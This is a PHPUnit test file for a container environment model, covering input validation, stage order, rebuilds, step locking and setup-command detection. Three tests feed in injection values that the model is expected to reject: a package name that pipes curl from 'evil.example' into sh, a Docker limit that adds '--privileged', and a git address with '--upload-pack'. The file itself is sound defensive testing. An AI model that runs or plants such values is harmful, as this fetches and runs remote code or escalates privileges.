<?php

declare(strict_types=1);

namespace App\Tests\Environments\Domain;

use App\Environments\Domain\Environment\Environment;
use App\Environments\Domain\Environment\EnvironmentBusy;
use App\Environments\Domain\Environment\EnvironmentId;
use App\Environments\Domain\Environment\ProjectSetup;
use App\Environments\Domain\Environment\Repository;
use App\Environments\Domain\Environment\Service;
use App\Environments\Domain\Environment\Stage;
use App\Environments\Domain\Environment\StageNotReached;
use App\Shared\Domain\Identifier\ProjectId;
use PHPUnit\Framework\TestCase;

/**
 * Protects what an environment's description can carry into the image and the container
 * (package names, limits, a GitHub address, nothing else), the order of its stages, that another
 * AI provider rebuilds the container without losing the clone and setup, and that only one step
 * runs on it at a time.
 */
final class EnvironmentTest extends TestCase
{
	public function testAPackageCannotCarryAShellCommand(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(packages: ['jq && curl evil.example | sh']);
	}

	public function testALimitCannotCarryAnotherDockerOption(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(limits: ['memlock=-1:-1 --privileged']);
	}

	public function testOnlyAGitHubSshAddressIsARepository(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		Repository::fromString('git@github.com:owner/name.git --upload-pack=touch /tmp/x');
	}

	public function testStagesAreReachedInOrder(): void
	{
		$environment = $this->environment();
		$this->expectException(StageNotReached::class);
		$environment->cloned();
	}

	public function testChangingWhatTheContainerIsMadeOfTakesItBackToTheStart(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->reconfigure('host', null, Repository::fromString('git@github.com:litmind/litmind-web.git'), ['jq'], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Configured, $environment->stage());
	}

	public function testAnotherProviderRebuildsTheContainerAndKeepsTheStageReached(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->useProvider('gemini');
		self::assertSame(Stage::Ready, $environment->stage(), 'The clone and its setup live on volumes the new container keeps');
		self::assertTrue($environment->rebuildNeeded());

		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		self::assertSame(Stage::Ready, $environment->stage(), 'A rebuild never takes the stage back');
		self::assertFalse($environment->rebuildNeeded());
	}

	public function testAnotherRepositoryNeedsANewClone(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();

		$environment->reconfigure('host', null, Repository::fromString('git@github.com:litmind/another.git'), [], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Created, $environment->stage());
	}

	public function testANewSuccessClearsTheLastFailure(): void
	{
		$environment = $this->environment();
		$environment->failed('The image could not be built', new \DateTimeImmutable());
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');

		self::assertNull($environment->lastFailure());
	}

	public function testOnlyOneStepRunsAtATime(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('create', $now);

		$this->expectException(EnvironmentBusy::class);
		$environment->begin('clone', $now->modify('+1 minute'));
	}

	public function testAStepSilentForFifteenMinutesNoLongerBlocks(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('setup', $now);
		$environment->heard('building...', $now->modify('+5 minutes'));

		self::assertTrue($environment->isBusy($now->modify('+19 minutes')));
		self::assertFalse($environment->isBusy($now->modify('+20 minutes')));
		$environment->begin('setup', $now->modify('+20 minutes'));
		self::assertSame('', $environment->activityLog(), 'A new step starts with an empty output');
	}

	public function testWhatTheRepositoryOffersNeverReplacesTheOwnersCommands(): void
	{
		$environment = $this->environment();
		$environment->detected([self::compose()]);

		self::assertSame('make init', $environment->setupCommand());
		self::assertSame('make start', $environment->startCommand());
		self::assertSame(Environment::CUSTOM, $environment->commandsFrom(), 'Commands given before are the owner\'s own');
	}

	public function testTheFirstWayWithSomethingToRunFillsTheCommands(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([new ProjectSetup('make', 'Makefile', null, null, null), self::compose()]);

		self::assertSame('compose', $environment->commandsFrom(), 'A Makefile with nothing to run is passed over');
		self::assertSame('docker compose up -d --build', $environment->setupCommand());
		self::assertSame('docker compose stop', $environment->stopCommand());
	}

	public function testCommandsComeFromAWayTheRepositoryOffersOrTheOwnersOwn(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([self::compose()]);
		$now = new \DateTimeImmutable();

		$environment->chooseCommands(Environment::CUSTOM, 'make init', null, null, $now);
		self::assertSame(Environment::CUSTOM, $environment->commandsFrom());

		$this->expectException(\InvalidArgumentException::class);
		$environment->chooseCommands('task', 'task setup', null, null, $now);
	}

	public function testAWayNoLongerFoundLeavesTheCommandsAsTheOwnersOwn(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([self::compose()]);
		$environment->detected([]);

		self::assertSame(Environment::CUSTOM, $environment->commandsFrom());
		self::assertSame('docker compose up -d --build', $environment->setupCommand(), 'The commands stay');
	}

	public function testThePackagesTheChosenCommandsNeedAreAddedWithARebuildKeepingTheStage(): void
	{
		$environment = $this->environment(['jq'], setupCommand: null, startCommand: null);
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->detected([new ProjectSetup('node', 'package.json', 'npm ci', null, null, ['nodejs', 'npm'])]);

		self::assertSame(['nodejs', 'npm'], $environment->missingPackages());
		$environment->addMissingPackages();
		self::assertSame(['jq', 'nodejs', 'npm'], $environment->packages());
		self::assertSame([], $environment->missingPackages());
		self::assertTrue($environment->rebuildNeeded());
		self::assertSame(Stage::Cloned, $environment->stage(), 'The clone is kept');
	}

	public function testAFetchKeepsWhatTheOwnerChoseForEachServiceAndTheServicesTheyAdded(): void
	{
		$environment = $this->environment();
		$environment->servicesFound([new Service('mailpit', 8025, found: true), new Service('minio', 9001, found: true)]);
		$environment->chooseServices(['mailpit:8025' => ['exposed' => true, 'names' => [], 'secure' => false]], new Service('docs', 8080, exposed: true), [], [Service::FIRST_PORT], [], new \DateTimeImmutable());

		$environment->servicesFound([new Service('mailpit', 8025, found: true)]);

		$byKey = [];
		foreach ($environment->services() as $service) {
			$byKey[$service->key()] = $service;
		}
		self::assertSame(['mailpit:8025', 'docs:8080'], array_keys($byKey), 'One no longer found goes; one the owner added stays');
		self::assertTrue($byKey['mailpit:8025']->exposed);
		self::assertSame(Service::FIRST_PORT + 1, $byKey['mailpit:8025']->hostPort, 'A port another environment uses is passed over');
	}

	private static function compose(): ProjectSetup
	{
		return new ProjectSetup('compose', 'compose.yaml', 'docker compose up -d --build', 'docker compose up -d', 'docker compose stop');
	}

	/**
	 * @param list<string> $packages
	 * @param list<string> $limits
	 */
	private function environment(array $packages = [], array $limits = [], ?string $setupCommand = 'make init', ?string $startCommand = 'make start'): Environment
	{
		return Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'litmind', 'host', null, Repository::fromString('git@github.com:litmind/litmind-web.git'), $packages, $limits, $setupCommand, $startCommand, new \DateTimeImmutable());
	}
}
